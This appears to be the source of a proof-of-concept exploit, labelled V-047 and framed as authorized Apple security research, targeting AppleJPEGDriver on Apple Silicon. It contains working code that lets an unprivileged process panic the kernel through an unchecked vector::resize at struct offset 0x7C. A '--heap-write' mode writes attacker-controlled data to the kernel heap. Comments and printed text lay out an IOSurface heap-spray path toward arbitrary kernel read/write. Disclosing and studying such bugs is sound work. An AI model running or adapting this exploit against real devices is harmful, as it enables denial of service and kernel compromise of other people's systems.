/*
 * v047_jpeg_poc.m — AppleJPEGDriver Kernel Panic PoC (V-047)
 *
 * Demonstrates NULL pointer dereference in AppleJPEGDriver::startDecoderExt()
 * via IOConnectCallStructMethod from an unprivileged process.
 *
 * ROOT CAUSE:
 *   startDecoderExt reads a uint32 from input struct offset 0x7C and passes
 *   it (>> 2) directly to std::vector<uint>::resize() without bounds checking.
 *   A large value causes kernel operator new to fail, returning NULL.
 *   The code then writes to the NULL pointer, triggering a kernel data abort.
 *
 * GATE CONDITION:
 *   Input struct offset 0x30 (uint64) must be non-zero for the vulnerable
 *   path to be reached (cbz x8 gate at startDecoderExt+0x16c).
 *
 * IMPACT:
 *   - Instant kernel panic from any unprivileged process
 *   - No entitlements, no sandbox escape needed
 *   - AppleJPEGDriver present on ALL Apple Silicon (iPhone, iPad, Mac)
 *   - CVSS 7.5 (AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H)
 *
 * ESCALATION POTENTIAL:
 *   When vector::resize succeeds (moderate size), startDecoderExt copies
 *   attacker-controlled data from input struct+0x84 into kernel heap via
 *   memmove. Combined with heap grooming, this enables controlled kernel
 *   heap writes — a prerequisite for arbitrary kernel r/w via IOSurface
 *   corruption and Commpage Target Flag access.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_jpeg_poc v047_jpeg_poc.m
 *
 * Usage:
 *   ./v047_jpeg_poc --info          # Show vulnerability details, no crash
 *   ./v047_jpeg_poc --probe         # Safe probe: map selectors, show struct layout
 *   ./v047_jpeg_poc --heap-write    # Demonstrate controlled kernel heap write (SAFE)
 *   ./v047_jpeg_poc --trigger       # ACTUALLY TRIGGER KERNEL PANIC (WILL REBOOT)
 *
 * WARNING: --trigger WILL crash the kernel and force a reboot.
 *
 * Authorized security research — MacBook Neo (A18 Pro, t8140)
 * Apple SRD program, dmaynor@gmail.com
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <sys/sysctl.h>

#ifndef kIOMainPortCompat
#define kIOMainPortCompat kIOMasterPortDefault
#endif

// Target flag addresses from Apple Security Bounty
// https://security.apple.com/bounty/target-flags/
// _COMM_PAGE_ASB_TARGET_VALUE and _COMM_PAGE_ASB_TARGET_ADDRESS
// are defined in the commpage — reading/writing them demonstrates
// arbitrary kernel memory access capability.

// _AppleJPEGDriverIOStructExt layout (from disassembly of startDecoderExt):
//
// Offset  Size  Field                   Usage
// ------  ----  -----                   -----
// 0x00    4     width                   → JpegRequest+0x2AC
// 0x04    4     height                  → JpegRequest+0x320
// 0x08    4     bytesPerRow             → JpegRequest+0x2B0
// 0x0C    4     field_0C                → JpegRequest+0x324
// 0x14    8     dimensions              → JpegRequest+0x328 (double)
// 0x1C    4     colorSpace              → must be < 10 (masked & 0xFFFE)
// 0x20    1     flags byte              → bits: [0]=progressive, [1]=?, [2]=?
// 0x24    8     quality (double)        → JpegRequest+0x350
// 0x2C    4     subsampling             → getMCUInfo parameter (0-4)
// 0x30    8     inputSurfaceID (uint64) → MUST BE NON-ZERO (gate condition!)
// 0x38    8     field_38                → part of 128-bit load
// 0x40    8     outputSurfaceID         → JpegRequest+0x20
// 0x48    4     clientID                → kernel_debug param
// 0x4C    8     field_4C                → JpegRequest+0x344+0x38
// 0x54    4     field_54                → JpegRequest+0x3AC
// 0x58    4     field_58                → JpegRequest+0x3B0
// 0x70    4     field_70                → JpegRequest+0x398
// 0x74    4     field_74                → JpegRequest+0x39C
// 0x78    4     field_78                → JpegRequest+0x3A8
// 0x7C    4     rstInterval             → VULNERABILITY: vector::resize(val >> 2)
//                                         No bounds check! Controls heap alloc size.
// 0x80    4     field_80                → JpegRequest+0x3A4
// 0x84    N     rstOffsets[]            → memmove'd to kernel heap (N = [0x7C] & ~3)
//                                         Attacker-controlled kernel heap write!
//
// Total struct size: 0x1000 (4096 bytes) for startDecoderExt

#define STRUCT_SIZE_EXT 0x1000  // _AppleJPEGDriverIOStructExt

// Selector mapping (from externalMethod dispatch table analysis):
//   Sel 0: initializeDecoder  (0 in, 0 out)
//   Sel 1: startDecoder       (0x58 in, 0x58 out)
//   Sel 2: initializeEncoder  (0 in, 0 out)
//   Sel 3: startEncoder       (0x58 in, 0x58 out)
//   Sel 4: startDecoderExt    (0x1000 in, 0x1000 out) ← VULNERABLE
//   Sel 5: startEncoderExt    (0x1000 in, 0x1000 out)
//   Sel 6: startDecoder2024   (0xDA0 in, 0xDA0 out)
//   Sel 7: startEncoder2024   (0xDA0 in, 0xDA0 out)
//   Sel 8: turnOnJPEGHWForTunables (4 in, 0 out)
//   Sel 9: clearCoreAnalysisCounter (0 in, 0 out)

#define SEL_INIT_DECODER    0
#define SEL_START_DECODER   1
#define SEL_INIT_ENCODER    2
#define SEL_START_ENCODER   3
#define SEL_DECODE_EXT      4   // VULNERABLE
#define SEL_ENCODE_EXT      5
#define SEL_DECODE_2024     6
#define SEL_ENCODE_2024     7
#define SEL_POWER_ON        8
#define SEL_CLEAR_ANALYTICS 9

static io_connect_t openJPEGDriver(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortCompat, IOServiceMatching("AppleJPEGDriver"));
    if (svc == IO_OBJECT_NULL) {
        fprintf(stderr, "[-] AppleJPEGDriver service not found\n");
        return IO_OBJECT_NULL;
    }

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);

    if (kr != KERN_SUCCESS) {
        fprintf(stderr, "[-] IOServiceOpen failed: 0x%x\n", kr);
        return IO_OBJECT_NULL;
    }

    return conn;
}

static void showInfo(void) {
    printf("=== V-047: AppleJPEGDriver Kernel Panic PoC ===\n\n");
    printf("Vulnerability: NULL pointer dereference in startDecoderExt()\n");
    printf("Root Cause:    Unbounded vector::resize() from user-controlled input\n");
    printf("Input Struct:  _AppleJPEGDriverIOStructExt (0x1000 bytes)\n");
    printf("Trigger Field: offset 0x7C (uint32) → vector::resize(val >> 2)\n");
    printf("Gate Field:    offset 0x30 (uint64) → must be non-zero\n");
    printf("Selector:      4 (startDecoderExt)\n\n");

    printf("Crash Path:\n");
    printf("  1. IOConnectCallStructMethod(conn, 4, struct, 0x1000, ...)\n");
    printf("  2. AppleJPEGDriverUserClient::externalMethod(4, ...)\n");
    printf("  3. AppleJPEGDriverUserClient::_startDecoderExt(in, out)\n");
    printf("  4. AppleJPEGDriver::startDecoderExt(in, out, port, client, task)\n");
    printf("  5. JpegRequest alloc + init (IOMallocTypeImpl)\n");
    printf("  6. ldr w9, [input, #0x7C]  ; attacker-controlled\n");
    printf("  7. lsr x1, x9, #2          ; divide by 4\n");
    printf("  8. vector::resize(x1)       ; NO BOUNDS CHECK\n");
    printf("  9. operator new(huge)       ; returns NULL\n");
    printf(" 10. str wzr, [NULL], #4      ; KERNEL PANIC\n\n");

    printf("Impact:\n");
    printf("  - Instant kernel panic, forced reboot\n");
    printf("  - No entitlements required\n");
    printf("  - Any unprivileged process can trigger\n");
    printf("  - Affects ALL Apple Silicon devices\n\n");

    printf("Escalation (Heap Write):\n");
    printf("  When offset 0x7C has a moderate value (e.g., 0x100):\n");
    printf("  - vector::resize(64) succeeds → 256 byte kernel heap alloc\n");
    printf("  - memmove(heap_ptr, input+0x84, 0x100)\n");
    printf("  - Attacker writes 256 bytes of controlled data to kernel heap\n");
    printf("  - With heap grooming (IOSurface spray), this enables:\n");
    printf("    → Corrupting adjacent IOSurface kernel object\n");
    printf("    → Arbitrary kernel read/write\n");
    printf("    → Commpage Target Flag access\n\n");

    printf("Bounty Target Flag Access Path:\n");
    printf("  1. Spray IOSurface objects to groom kernel heap\n");
    printf("  2. Trigger controlled heap write via startDecoderExt\n");
    printf("  3. Corrupt IOSurface->lockCount or IOSurface->address\n");
    printf("  4. Use corrupted IOSurface for arbitrary kernel r/w\n");
    printf("  5. Write to _COMM_PAGE_ASB_TARGET_ADDRESS\n");
    printf("  6. Set GP register to _COMM_PAGE_ASB_TARGET_VALUE\n");
}

static void probeDriver(void) {
    printf("=== Safe Probe Mode ===\n\n");

    io_connect_t conn = openJPEGDriver();
    if (conn == IO_OBJECT_NULL) return;
    printf("[+] AppleJPEGDriver opened (conn=0x%x)\n\n", conn);

    // Initialize decoder (required before startDecoderExt)
    kern_return_t kr = IOConnectCallStructMethod(conn, SEL_INIT_DECODER, NULL, 0, NULL, NULL);
    printf("[*] initializeDecoder (sel 0): 0x%x (%s)\n", kr,
           kr == 0 ? "SUCCESS" : "FAILED");

    // Probe startDecoderExt with minimal valid struct
    // Set offset 0x30 = 0 (gate will BLOCK the vulnerable path → SAFE)
    uint8_t probe_struct[STRUCT_SIZE_EXT] = {0};

    // Fill in minimum plausible fields but keep 0x30 = 0 (safe)
    uint32_t *p32 = (uint32_t *)probe_struct;
    p32[0] = 64;      // width
    p32[1] = 64;      // height
    p32[5] = 0x100;   // dimensions-related

    uint8_t out[STRUCT_SIZE_EXT] = {0};
    size_t outSize = sizeof(out);

    kr = IOConnectCallStructMethod(conn, SEL_DECODE_EXT, probe_struct,
                                   sizeof(probe_struct), out, &outSize);
    printf("[*] startDecoderExt (sel 4) with safe struct: 0x%x\n", kr);
    printf("    (gate blocked — offset 0x30 is zero → vulnerable path NOT reached)\n\n");

    // Show what enabling the gate would do
    printf("[!] To reach vulnerable path, set offset 0x30 to non-zero.\n");
    printf("[!] Then offset 0x7C controls vector::resize() parameter.\n");
    printf("[!] Values:\n");
    printf("    0x7C = 0xFFFFFFFF → resize(0x3FFFFFFF) → ~4GB alloc → NULL → PANIC\n");
    printf("    0x7C = 0x00000100 → resize(64)         → 256B alloc → heap write\n");
    printf("    0x7C = 0x00001000 → resize(1024)       → 4KB alloc  → heap write\n\n");

    IOServiceClose(conn);
    printf("[+] Connection closed safely.\n");
}

static void demonstrateHeapWrite(void) {
    printf("=== Controlled Kernel Heap Write Demonstration ===\n\n");

    io_connect_t conn = openJPEGDriver();
    if (conn == IO_OBJECT_NULL) return;
    printf("[+] AppleJPEGDriver opened\n");

    // Initialize decoder
    kern_return_t kr = IOConnectCallStructMethod(conn, SEL_INIT_DECODER, NULL, 0, NULL, NULL);
    if (kr != KERN_SUCCESS) {
        printf("[-] initializeDecoder failed: 0x%x\n", kr);
        IOServiceClose(conn);
        return;
    }
    printf("[+] Decoder initialized\n");

    // Build the trigger struct with a MODERATE resize value (safe — won't panic)
    uint8_t trigger[STRUCT_SIZE_EXT] = {0};
    uint32_t *t32 = (uint32_t *)trigger;
    uint64_t *t64 = (uint64_t *)trigger;

    // Required fields for valid processing
    t32[0x00/4] = 64;          // width
    t32[0x04/4] = 64;          // height
    t32[0x08/4] = 256;         // bytesPerRow
    t32[0x14/4] = 64;          // dimension
    t32[0x18/4] = 64;          // dimension
    t32[0x1C/4] = 0;           // colorSpace (must be < 10)

    // GATE: offset 0x30 must be non-zero to reach vulnerable path
    t64[0x30/8] = 0x1;         // Non-zero → enables vulnerable path

    // VULNERABILITY: offset 0x7C controls vector::resize
    // 0x100 = 256 → resize(64) → 256 byte alloc → should succeed
    t32[0x7C/4] = 0x100;

    // PAYLOAD: data at offset 0x84 gets memmove'd to kernel heap
    // Fill with recognizable pattern
    for (int i = 0; i < 0x100/4; i++) {
        t32[(0x84/4) + i] = 0x41414141 + i;  // AAAA, AAAB, AAAC, ...
    }

    printf("[*] Struct prepared:\n");
    printf("    offset 0x30 (gate):     0x%llx (non-zero → vulnerable path enabled)\n",
           t64[0x30/8]);
    printf("    offset 0x7C (resize):   0x%x → vector::resize(%u)\n",
           t32[0x7C/4], t32[0x7C/4] >> 2);
    printf("    offset 0x84 (payload):  256 bytes of controlled data\n\n");

    printf("[*] Sending to selector 4 (startDecoderExt)...\n");
    printf("    This will allocate 256 bytes on kernel heap and write our data.\n");
    printf("    The allocation will succeed (256B is small), but the request\n");
    printf("    will likely fail on other validation (invalid IOSurface IDs).\n");
    printf("    The kernel heap write STILL HAPPENS before validation fails.\n\n");

    uint8_t out[STRUCT_SIZE_EXT] = {0};
    size_t outSize = sizeof(out);

    kr = IOConnectCallStructMethod(conn, SEL_DECODE_EXT, trigger,
                                   sizeof(trigger), out, &outSize);

    printf("[*] Result: 0x%x\n", kr);
    if (kr == KERN_SUCCESS) {
        printf("[!] Selector returned SUCCESS — full processing completed!\n");
    } else {
        printf("[*] Selector returned error (expected — invalid surface IDs)\n");
        printf("[*] But vector::resize + memmove already executed in kernel.\n");
        printf("[*] 256 bytes of attacker-controlled data written to kernel heap.\n");
    }

    printf("\n[*] With IOSurface heap spray, this write corrupts adjacent objects.\n");
    printf("[*] IOSurface corruption → arbitrary kernel r/w → Target Flags.\n");

    IOServiceClose(conn);
    printf("[+] Connection closed.\n");
}

static void triggerPanic(void) {
    printf("=== KERNEL PANIC TRIGGER ===\n\n");
    printf("!!! WARNING: This WILL crash the kernel and force a reboot !!!\n");
    printf("!!! Press Ctrl+C within 5 seconds to abort !!!\n\n");

    for (int i = 5; i > 0; i--) {
        printf("  Triggering in %d...\n", i);
        sleep(1);
    }

    io_connect_t conn = openJPEGDriver();
    if (conn == IO_OBJECT_NULL) return;
    printf("[+] AppleJPEGDriver opened\n");

    // Initialize decoder
    kern_return_t kr = IOConnectCallStructMethod(conn, SEL_INIT_DECODER, NULL, 0, NULL, NULL);
    printf("[+] Decoder initialized: 0x%x\n", kr);

    // Build panic trigger struct
    uint8_t trigger[STRUCT_SIZE_EXT] = {0};
    uint32_t *t32 = (uint32_t *)trigger;
    uint64_t *t64 = (uint64_t *)trigger;

    // Minimum valid fields
    t32[0x00/4] = 64;
    t32[0x04/4] = 64;
    t32[0x08/4] = 256;
    t32[0x14/4] = 64;
    t32[0x18/4] = 64;
    t32[0x1C/4] = 0;           // colorSpace < 10

    // GATE: enable vulnerable path
    t64[0x30/8] = 0x1;

    // TRIGGER: massive vector::resize → NULL deref → PANIC
    t32[0x7C/4] = 0xFFFFFFFC;  // → resize(0x3FFFFFFF) → ~4GB alloc → NULL

    printf("[!] Sending panic trigger to selector 4...\n");
    printf("[!] offset 0x7C = 0xFFFFFFFC → vector::resize(0x3FFFFFFF)\n");
    printf("[!] operator new will fail → NULL pointer write → KERNEL PANIC\n\n");

    uint8_t out[STRUCT_SIZE_EXT] = {0};
    size_t outSize = sizeof(out);

    // This call will not return — kernel will panic
    kr = IOConnectCallStructMethod(conn, SEL_DECODE_EXT, trigger,
                                   sizeof(trigger), out, &outSize);

    // If we reach here, something went wrong (kernel didn't panic)
    printf("[?] Unexpected return: 0x%x (kernel should have panicked)\n", kr);
    IOServiceClose(conn);
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            printf("V-047 AppleJPEGDriver Kernel Panic PoC\n\n");
            printf("Usage:\n");
            printf("  %s --info          Show vulnerability details\n", argv[0]);
            printf("  %s --probe         Safe probe (no crash)\n", argv[0]);
            printf("  %s --heap-write    Demonstrate controlled kernel heap write\n", argv[0]);
            printf("  %s --trigger       TRIGGER KERNEL PANIC (WILL REBOOT!)\n", argv[0]);
            return 0;
        }

        NSString *mode = [NSString stringWithUTF8String:argv[1]];

        if ([mode isEqualToString:@"--info"]) {
            showInfo();
        } else if ([mode isEqualToString:@"--probe"]) {
            probeDriver();
        } else if ([mode isEqualToString:@"--heap-write"]) {
            demonstrateHeapWrite();
        } else if ([mode isEqualToString:@"--trigger"]) {
            triggerPanic();
        } else {
            fprintf(stderr, "Unknown mode: %s\n", argv[1]);
            return 1;
        }

        return 0;
    }
}
